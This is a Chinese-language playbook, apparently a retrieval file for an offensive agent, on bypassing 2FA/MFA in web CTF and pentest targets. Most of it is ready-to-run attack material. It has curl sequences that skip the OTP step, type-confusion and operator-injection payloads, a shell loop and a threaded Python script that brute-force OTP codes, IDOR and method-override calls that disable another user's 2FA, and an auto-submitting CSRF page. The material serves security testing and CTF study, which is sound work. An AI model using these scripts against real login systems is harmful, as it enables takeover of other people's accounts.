---
title: 二次认证（2FA/MFA）绕过
categories: ["web"]
topics: ["2FA 绕过", "MFA", "OTP", "验证码重放"]
signals: ["otp", "totp", "2fa", "verify", "backup_code"]
load_when: 目标登录后有 OTP/TOTP/短信验证码步骤，或存在 /verify-2fa、/disable-2fa 等端点时
---

# 二次认证（2FA/MFA）绕过

> **适用版本**：通用 Web / TOTP RFC 6238 实现 / 短信 OTP 网关 / 备份码系统；CTF 常见于 `verify.php`、`/api/2fa/validate`、`/settings/security`
> **最后更新**：2026-12-06
> **覆盖**：OTP 暴力与重放、响应篡改（false→true）、跳过步骤访问后续端点、备份码复用/可预测、时间窗滥用、禁用 2FA 接口未鉴权、CSRF 关闭 2FA、状态机缺陷
> **参考**：OWASP MFA Cheat Sheet、OWASP WSTG-ATHN-05、CWE-287

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：登录流程**分两步**——`POST /login` 返回 200/302 但只下发“半认证”状态（cookie/session 中 `mfa_pending=1`、`partial=true`、JWT 含 `amr:["pwd"]`），随后才要求提交 OTP。

第二信号：**OTP 校验通过与否由响应/前端判断**。典型是 JSON `{"success":false}` 被前端用于决定跳转，后端仅返回数据；或 `Set-Cookie: logged_in=false` 由客户端改成 `true`。

第三信号：**后续端点不校验 MFA 完成度**。带着半认证 cookie 直接请求 `/dashboard`、`/api/user/info`、`/settings` 能拿到数据——说明 MFA 只是 UI 层门禁。

5 分钟命令清单（bash）：

```bash
BASE=http://T
# 1. 第一步登录，保存半认证态
curl -s -c jar1.txt -d 'username=u&password=p' "$BASE/login" -o /tmp/s1.html
# 2. 跳过 OTP，直接访问受保护端点
for p in /dashboard /api/me /settings /admin; do
  printf '%-12s ' "$p"; curl -s -o /dev/null -w '%{http_code} %{size_download}\n' -b jar1.txt "$BASE$p"
done
# 3. 观察 OTP 端点响应结构（成功/失败对比）
curl -s -b jar1.txt -d 'otp=000000' "$BASE/verify-2fa"
curl -s -b jar1.txt -d 'otp=' "$BASE/verify-2fa"
# 4. 尝试空值/数组/重复参数
curl -s -b jar1.txt -d 'otp[]=1' "$BASE/verify-2fa"
curl -s -b jar1.txt -d 'otp=1&otp=1&otp=1' "$BASE/verify-2fa"
# 5. 禁用 2FA 端点是否鉴权
curl -s -o /dev/null -w 'disable=%{http_code}\n' -b jar1.txt -X POST "$BASE/api/2fa/disable"
```

| 现象 | 推断 |
| --- | --- |
| 半认证 cookie 直达 `/dashboard` 返回 200 | 步骤可跳过（**已验证条件**：页面含用户数据） |
| OTP 失败响应含 `success:false` 且页面不跳转 | 客户端判定 → 可改包绕过（需实测前端逻辑） |
| 同一 OTP 连续提交两次都成功 | 验证码未一次性销毁 → 重放 |
| 6 位 OTP 可无限制尝试 | 暴力可行（10^6，需评估速率） |
| `otp=` 空值返回成功 | 空值绕过 |
| `/api/2fa/disable` 无 body 也返回 200 | 禁用接口缺鉴权/缺再认证 |
| 备份码列表在响应中明文出现 | 备份码泄露（进一步可枚举/复用） |
| OTP 有效期明显超过 30s（如 5 分钟） | 时间窗滥用 |

## 核心知识点

### 1. 认证状态机缺陷（最常见的一类）

MFA 的正确实现要求：半认证态 (`amr=pwd` / `mfa_pending`) 只能访问 MFA 相关端点，其余一律拒绝。缺陷形态：

- **无服务端状态标记**：第一步登录后直接签发完整会话，前端只负责“引导”到 OTP 页。攻击者跳过页面直接访问。
- **标记只在前端**：`sessionStorage.need_2fa = true`，删除即过。
- **标记可伪造**：JWT 中 `"2fa":false` 未被签名保护，或服务端信任客户端回传的 `mfa_verified=true`。
- **标记可篡改**：cookie 为 `mfa_pending=0`（明文），改值即完成。
- **步骤可乱序**：`/verify-2fa` 之前先请求 `/login/success` 直接置位完成标志。

### 2. OTP 校验实现缺陷

- **无频率限制**：可爆破全部 10^6（或 4 位 10^4）组合；CTF 里常配合批量请求在数分钟内完成。
- **无尝试次数锁定**：错误次数不清零、不锁定账号。
- **无一次性销毁**：验证成功后 token 未标记 `used_at`，同一 OTP 可重复提交（配合 CSRF/会话固定可复用）。
- **错误处理泄露**：响应区分“码错误”与“码过期”，帮助缩小窗口。
- **空值/类型混淆**：`otp=`、`otp[]=1`、`otp=0`（PHP 松散比较 `"0" == false`）、`otp=000000` 绕过。
- **比较方式不安全**：PHP `==` 松散比较、`strcmp` 返回值误用、JS `==` 与时区字符串比较。

### 3. TOTP 时间窗与算法滥用

RFC 6238 默认步长 30s，实现常允许 ±1 或 ±2 个窗口（容忍时钟漂移）。缺陷：

- **窗口过大**（±10 分钟）：同一码长期有效，重放窗口极宽。
- **窗口基于服务器时间且不回退**：请求参数 `timestamp` 可控时可直接指定任意时间窗。
- **共享密钥泄露**：`/api/2fa/setup` 返回 `secret` 未校验当前密码；或 `qr` 接口在未完成 2FA 时可达 → 拿到别人 secret 自行生成 OTP。
- **算法降级**：`digits`/`period`/`algorithm` 参数可控（`?digits=1` 使候选空间降到 10）。

### 4. 备份码（recovery code）缺陷

- 生成后**不失效**，可无限复用；
- 数量过少（如 4 个 4 位码），可爆破；
- 备份码可预测（`md5(username)+i`、`0000-0000-0000-0001` 递增）；
- 备份码仅在客户端校验（同一接口对备份码返回 `success:true` 无条件）；
- 备份码列表未脱敏返回，或 `/api/2fa/backup-codes` 无鉴权。

### 5. 禁用/重置 2FA 接口缺陷

- **缺少再认证**：`POST /api/2fa/disable` 只校验会话，不要求当前密码/OTP → 会话被窃即可永久关闭 2FA（本应是最强防护点）。
- **缺少 CSRF 保护**：跨站表单提交即可关闭 → 攻击者先用 CSRF 关闭 2FA，再用已知密码登录。
- **IDOR**：`disable` 接受 `user_id` 参数，可关闭他人 2FA。
- **重置流程旁路**：`/forgot` + 邮箱不可达时“客服重置 MFA”接口无校验。
- **方法覆盖**：`_method=DELETE`、`X-HTTP-Method-Override` 绕过路由级鉴权。

### 6. 响应篡改与前端信任

当判定逻辑在客户端：

- JSON 改 `{"success":false}` → `true`；HTTP 状态码 403 → 200；
- cookie 改 `two_factor_verified=false` → `true`、`logged_in=0` → `1`；
- 302 `Location: /verify-2fa` → 改为 `/dashboard`（若后续页面仅靠前端路由，可跳过）；
- JS 变量 `window.__MFA_REQUIRED__` 控制渲染，直接改 DOM 或调用内部 API。

**注意**：这类“仅客户端”缺陷必须在**禁用浏览器的自动化请求**下验证——直接用 `curl` 带原 cookie 请求目标页，若返回真实数据则服务端确实没校验（**已验证**）；若 curl 被 302 到验证页，则只是前端绕过，价值有限（仅用于社工/钓鱼链）。

### 7. MFA 与其它漏洞的组合

- 2FA 绕过 + 密码重置：重置密码后仍卡在 2FA，但若"重置流程本身免 MFA"且可改绑邮箱，则链路打通。
- 2FA 绕过 + 会话固定：固定半认证会话，待受害者完成 2FA 后接管（完整认证态）。
- 2FA 绕过 + OAuth：`amr` 声明可伪造，或第三方登录不触发 MFA 策略。
- 2FA 绕过 + 竞态：并发提交正确/错误 OTP，命中计数器检查的 TOCTOU。

## 攻击链与解题流程

### Step 1 — 绘制完整认证状态机

**目的**：列出所有 2FA 相关端点与状态转移，找出“该拒未拒”的边。

**命令**：

```bash
BASE=http://T
# 抓取登录第一步后的全部 cookie 与重定向链
curl -s -i -c jar1.txt -d 'username=u&password=p' "$BASE/login" | grep -Ei '^(HTTP/|location|set-cookie)'
# 枚举 MFA 相关端点
for p in /verify-2fa /2fa /mfa /otp /auth/otp /api/2fa/verify /settings/security /api/2fa/disable; do
  printf '%-22s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' -b jar1.txt "$BASE$p"
done
```

**前提**：拥有一个账号的密码；目标开启 2FA（CTF 通常直接给密码或允许注册）。

**失败分支**：
- 登录第一步就返回完整会话（无 2FA 分支）→ 说明 2FA 只在特定角色/网络下启用，尝试切换 UA/内网头/`role=admin`。
- 端点为 POST-only → 用 `-X POST -d ''` 逐个试。

### Step 2 — 步骤跳过验证（最高优先级）

**目的**：用半认证 cookie 直接访问 MFA 之后的资源。

**命令**：

```bash
for p in /dashboard /profile /api/user/info /admin /api/v1/me /settings /flag; do
  code=$(curl -s -o /tmp/o -w '%{http_code}' -b jar1.txt "$BASE$p")
  size=$(wc -c < /tmp/o)
  echo "$code $size $p"; grep -Eio 'welcome|admin|flag\{|email' /tmp/o | head -n 2
done
```

**判读**：200 + 非空且含用户数据 → **已验证**可跳过。302 到 `/verify-2fa` → 该端点有校验。

**前提**：Step 1 已保存半认证 cookie jar。

**失败分支**：全部 302 → 尝试绕过校验本身：`X-Forwarded-For: 127.0.0.1`、`X-Original-URL`、路径大小写 `/Dashboard`、`//dashboard`、`/dashboard/..;/`、添加 `.json`/`?_=` 后缀。

### Step 3 — OTP 校验逻辑攻击

**目的**：在不爆破的情况下让校验通过（类型混淆/空值/重放），或评估爆破可行性。

**命令**：

```bash
# 空值与类型混淆
for d in 'otp=' 'otp=0' 'otp[]=' 'otp[]=1' 'otp[$ne]=1' 'otp=null' 'otp=true'; do
  printf '%-14s ' "$d"; curl -s -b jar1.txt -d "$d" "$BASE/verify-2fa" | head -c 160; echo
done
# 用错误码探测是否有速率限制
for i in $(seq 1 20); do curl -s -o /dev/null -w '%{http_code} ' -b jar1.txt -d 'otp=000000' "$BASE/verify-2fa"; done; echo
# 重放：先取正确码（自己账号），成功后立刻重提
```

**前提**：能观察到成功/失败响应差异（先用自己的 OTP 走一遍成功流程作为基线）。

**失败分支**：全部返回同一错误 → 校验实现较严，进入 Step 4（爆破/时间窗）。

### Step 4 — 暴力、时间窗与备份码

**目的**：在有限速率下拿到有效码。

**命令**：

```bash
# 4.1 若为 4/6 位数字且无限流：批量爆破（注意并发与时长）
seq -w 0 999999 | xargs -P 30 -I{} sh -c \
  'r=$(curl -s -b jar1.txt -d "otp={}" http://T/verify-2fa); case "$r" in *success*true*|*dashboard*) echo "HIT {}";; esac'
# 4.2 时间窗：若接口接受时间参数
curl -s -b jar1.txt -d 'otp=123456&timestamp=1700000000' "$BASE/verify-2fa"
# 4.3 备份码：观察格式后尝试递增/复用
curl -s -b jar1.txt -d 'code=0000-0000-0000-0001&type=backup' "$BASE/verify-2fa"
```

**前提**：确认无锁定（Step 3 的 20 次试探未触发封禁）；若有限流，改用慢速 + 分布式或改走 Step 5。

**失败分支**：触发 429/账号锁定 → 停止爆破，记录为“有速率限制”，转向 Step 5 与禁用接口。

### Step 5 — 关闭 2FA 与接管收尾

**目的**：用“禁用 2FA”或“重置 MFA”接口彻底移除第二因子，再常规登录。

**命令**：

```bash
# 5.1 无 body 直接调用
curl -s -i -b jar1.txt -X POST "$BASE/api/2fa/disable" | head -n 8
# 5.2 方法覆盖
curl -s -i -b jar1.txt -X POST -d '_method=DELETE' "$BASE/api/2fa/disable" | head -n 8
# 5.3 IDOR：指定他人
curl -s -i -b jar1.txt -X POST -d 'user_id=victim' "$BASE/api/2fa/disable" | head -n 8
# 5.4 CSRF PoC（跨站自动提交）
cat > /tmp/csrf.html <<'EOF'
<form action="http://T/api/2fa/disable" method="POST"><input name="confirm" value="1"></form>
<script>document.forms[0].submit()</script>
EOF
```

**判读**：返回 200 且随后登录不再要求 OTP → **已验证**。返回 401/403 → 该接口有再认证，记录后结束。

**前提**：持有一个（哪怕是半认证的）会话；CSRF 变体还需目标无 `SameSite=Strict`。

**失败分支**：需要当前密码 → 结合密码重置链（另见 password-reset 篇）；需要 OTP → 回到 Step 4。

## 常见变体与绕过

- **响应包改 false→true**：Burp 拦截 `{"success":false,"message":"invalid code"}` 改为 `true`，前端跳转但后端仍半认证 → 必须在下一步验证是否真能访问数据，否则只是“UI 绕过”。
- **HTTP 状态码绕过**：403 → 200、`X-Status-Code` 头、`X-HTTP-Method-Override`。
- **跳过步骤直接访问**：`/dashboard`、`/api/*`、`/settings/password`、文件上传端点等常被遗漏。
- **空/弱 OTP**：`000000`、`123456`、`111111` 作为开发默认值；`otp=` 空值；`otp[]=a` 数组使比较失效。
- **PHP 松散比较**：`if ($_POST['otp'] == $real)` 时 `otp=0` 或 `otp[]=x` 可能通过（**需实测**，取决于版本与实现）。
- **OTP 复用**：成功后不销毁；或“同一码在窗口内可重复使用”，配合会话固定实现他人接管。
- **时间窗滥用**：`timestamp`/`window`/`tolerance` 参数可控；服务器时区处理错误使窗口放大到小时级。
- **备份码**：复用、可枚举（4-4-4 递增）、接口无鉴权返回、备份码登录不触发速率限制。
- **禁用接口未鉴权**：`/api/2fa/disable` 仅需会话；`/api/2fa/reset` 无需任何凭据（IDOR）。
- **CSRF 关闭 2FA**：无 CSRF token + `SameSite` 缺失 → 一次访问即永久降级。
- **MFA 策略旁路**：`/login?mfa=skip`、`?remember=1`、旧版移动端 API（`/api/v1/login` 不要求 MFA）、OAuth 回调直接签发完整会话。
- **竞态**：并发提交正确与错误 OTP，命中“先计数后校验”的窗口。
- **信任代理头**：`X-Forwarded-For: 127.0.0.1` 使应用认为来自可信网络而跳过 MFA。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.68+ / 8.x | 手工状态机探测、cookie 复用 |
| Burp Suite | 2023.x+ | 改包（false→true）、Intruder 爆破 OTP |
| ffuf | 2.1.0 | MFA 端点与后续资源枚举 |
| Python | 3.9+ | 状态机自动化、OTP 爆破 |
| requests | 2.28+ | 脚本会话管理 |
| pyotp | 2.9.0 | 生成 TOTP（当已知 secret） |
| oathtool | 2.6.7 | 命令行 TOTP 计算 |

### 模板 1：半认证态资源可达性扫描

```python
#!/usr/bin/env python3
# 用途：登录后仅拿半认证 cookie，扫描 MFA 之后资源的可达性
# 用法：python3 mfa_skip.py http://T /login u p
import sys, requests

base, login, user, pwd = sys.argv[1:5]
s = requests.Session()
r = s.post(base.rstrip('/') + login, data={"username": user, "password": pwd}, allow_redirects=False)
print("login:", r.status_code, "cookies:", dict(s.cookies))
paths = ["/dashboard", "/profile", "/api/me", "/api/user/info", "/settings",
         "/admin", "/api/v1/user", "/flag", "/api/2fa/disable"]
for p in paths:
    try:
        r = s.get(base.rstrip('/') + p, allow_redirects=False)
        body = r.text[:120].replace("\n", " ")
        print(f"{r.status_code:4} {len(r.content):7} {p:22} {body}")
    except Exception as e:
        print("ERR", p, e)
```

### 模板 2：OTP 爆破（带速率与命中判定）

```python
#!/usr/bin/env python3
# 用途：对无频率限制的 4/6 位 OTP 端点做受控爆破
# 用法：python3 otp_brute.py http://T/verify-2fa "PHPSESSID=abc" 6 10 0
import sys, itertools, requests
from concurrent.futures import ThreadPoolExecutor

url, cookie, digits, workers, start = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5])
hdr = {"Cookie": cookie}
hit = []

def try_code(n):
    code = str(n).zfill(digits)
    try:
        r = requests.post(url, data={"otp": code}, headers=hdr, timeout=8, allow_redirects=False)
        txt = r.text.lower()
        if r.status_code in (200, 302) and ("success" in txt and "false" not in txt or "dashboard" in txt or r.status_code == 302):
            hit.append(code); return code
    except Exception:
        pass
    return None

with ThreadPoolExecutor(max_workers=workers) as ex:
    for res in ex.map(try_code, range(start, 10 ** digits)):
        if res:
            print("[FOUND]", res); break
print("done", hit)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 改包 `false→true` 后看到页面跳转就判定绕过 | 报告结论错误，实际后端仍半认证 | 用 `curl` 带同一 cookie 直接请求 `/api/me`，返回数据才算成立 |
| 只测 GET 不测 POST 端点 | 漏报禁用 2FA 等写操作缺陷 | 对每个候选端点分别发 GET/POST/PUT/DELETE |
| 爆破前不测速率 | 触发锁定或得出“不可爆破”的错判 | 先发 20 次记录状态码与响应时间，再决定并发数 |
| 用自己的账号成功流程当基线 | 误判“必然成功”因为自己拿到了码 | 需区分“我的码有效”与“任意码有效”，用固定错误码验证拒绝逻辑 |
| 忽略 OTP 成功后 token 未销毁 | 漏报重放 | 成功提交一次后，原样重提同一码，观察第二次响应 |
| 时间窗测试用本地时间 | 结论不可复现 | 以服务器时间为准（`Date` 响应头），构造 ±窗口 的边界值 |
| 把 302 到验证页当成“有校验”而不测参数 | 漏报绕过 | 试 `?_=1`、`.json`、`//`、`%2e/`、大小写变体 |
| 未检查备份码接口 | 漏报更简单的路径 | 请求 `/api/2fa/backup-codes`、`/settings/2fa?reveal=1` 并检查响应 |

## 进阶方向

- **WebAuthn/FIDO2 绕过**：`origin` 校验缺失、`rpId` 通配、断言签名未验证、注册时 `userVerification` 可降级。
- **推送式 MFA 疲劳攻击**：反复触发推送直至用户误点（真实场景），CTF 中对应“无限重发验证码”接口。
- **SMS OTP 劫持**：号码改绑接口 + 换号不要求旧号验证；SS7 层面的运营商侧攻击（CTF 少见）。
- **认证状态机与竞态**：并发验证 2FA 与访问资源，命中检查/提交分离窗口。
- **联邦身份下的 MFA**：SAML `AuthnContext` 可伪造、OIDC `acr`/`amr` 未校验 → 直接声明“已完成 MFA”。

## 参考来源

1. OWASP Multifactor Authentication Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Multifactor_Authentication_Cheat_Sheet.html（访问于 2026-12-06）
2. OWASP WSTG - Testing for Weak Authentication — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/05-Testing_for_Weak_Authentication.html（访问于 2026-12-06）
3. PortSwigger - 2FA simple bypass / broken logic — https://portswigger.net/web-security/authentication/multi-factor（访问于 2026-12-06）
4. CWE-287: Improper Authentication — https://cwe.mitre.org/data/definitions/287.html（访问于 2026-12-06）
5. CWE-308: Use of Single-factor Authentication — https://cwe.mitre.org/data/definitions/308.html（访问于 2026-12-06）
6. RFC 6238 TOTP — https://datatracker.ietf.org/doc/html/rfc6238（访问于 2026-12-06）
7. NIST SP 800-63B 认证保证等级 — https://pages.nist.gov/800-63-3/sp800-63b.html（访问于 2026-12-06）
8. pyotp 文档 — https://pyauth.github.io/pyotp/（访问于 2026-12-06）
9. OWASP - Authentication Bypass 相关社区文章 — https://owasp.org/www-community/vulnerabilities/Authentication_Bypass（访问于 2026-12-06）
